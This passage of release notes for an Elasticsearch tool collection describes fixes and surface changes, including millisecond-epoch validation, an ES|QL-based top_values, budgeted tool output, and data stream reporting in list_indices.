- **`since` and `until` accept an epoch only in milliseconds, 13 digits or more.** `resolveBound` used to accept `\d{10,}` while its own comment said milliseconds, and Elasticsearch reads a bare number on a date field as `epoch_millis` — so a ten-digit epoch *in seconds* was accepted and resolved to 1970. `1756900000` gave a window thirteen years wide in the wrong decade, returning nothing, which is the silent-wrong-window failure that module exists to prevent. A bare number of 9 to 12 digits now gets its own refusal naming the unit; shorter than that (`15`, `2026`) is a typo rather than a unit error, so it falls through to the general message. **Multiplying by 1000 was the wrong fix**: a ten-digit number is ambiguous, not wrong, and guessing brings the same failure back in a different form.
- `src/tools/ecs/topValues.ts` runs an ES|QL `STATS` query rather than a `terms` aggregation. **Surface change:** it used to refuse an analysed field, translating one of three DSL fielddata error strings into advice; it now answers, because ES|QL aggregates `text`, `match_only_text` and a `doc_values: false` keyword without complaint, so there is no error left to translate. In its place it warns when nearly every event has its own value. See "ES|QL, and the internals it moved" above for both facts this rests on.
- **Eight tools became budgeted, and for six of them that is a surface change.** `get_document`, `get_aliases`, `get_index_template`, `elasticsearch_health` and `create_mapping` (default set) and `list_tasks`, `explain_allocation` and `get_task` all returned one fragment per item, or one blob, and now return a summary plus chunked detail with a `[Result budget: …]` notice when something was cut. What a caller must know: **the count is now in the summary and survives the trim** (`get_aliases` opens with "5000 indices carry an alias", `get_index_template` with "500 index templates"), so a shortened list can be told from a complete one; `get_index_template` no longer emits one fragment per template; and `elasticsearch_health` now names the not-green indices in the summary, for the `list_indices` reason — on a large cluster the useful line is the one saying what is broken, and letting the budget cut it while keeping 200 green rows would answer the wrong question.
- `list_indices` names an unhealthy **data stream** in its headline, by the logical name. The count judged only listed indices, and backing indices are hidden by default, so a red data stream reached the headline never — while the row carrying its status is exactly the part a trim can cut. `get_aliases` counts indices that *carry* an alias rather than every index (`GET /_alias` returns them all with an empty `aliases` key, which made the friendly branch unreachable and the count wrong). `get_index_template` shows a priority of `0` as `0` rather than "Not specified" — `||`, where `??` was meant, and 0 is the priority an operator picks when every other template should win. `explain_allocation` refuses `shard` or `primary` without `index`, because Elasticsearch takes the three as a set and otherwise explains an arbitrary unassigned shard. `top_values` reads its ES|QL columns by name: by position a reordering would not error, it would make every total `NaN`.
- `list_indices` also calls `indices.getDataStream`, and reports each data stream as a first-class entry by its logical name — the name `search`, `count`, `get_mappings`, `get_index_settings` and `field_caps` can all be queried with, and the one name `_cat/indices` never reports; it reports only the backing index, `.ds-name-2026.09.03-000001`, whether or not the pattern matches. **Surface change:** backing indices are hidden unless `verbose` is set — a year of daily logs is 365 of them, and listing them by default would bury the one useful new line in 365 unqueryable ones, which is exactly what `verbose` already means everywhere else in this tool. The structured payload gains two keys, not the one the design predicted: `dataStreams` and `dataStreamsOmitted`. The second exists because nothing bounds how many data streams a cluster can have, so they are fitted against the byte budget with priority over index rows rather than included on trust; `total`, `returned` and `omitted` continue to describe `indices` alone. `list_shards` is unchanged — a shard belongs to its backing index physically, so that stays the right unit there. It names no data stream anywhere, and its count line names no index at all (the second summary fragment does name indices, by their backing names, whenever a shard is not `STARTED`): passing a data stream's logical name works, because `_cat/shards` resolves it (measured on 9.1.0), but every row comes back named by its backing index and the structured payload's `index` key is the string the caller passed.
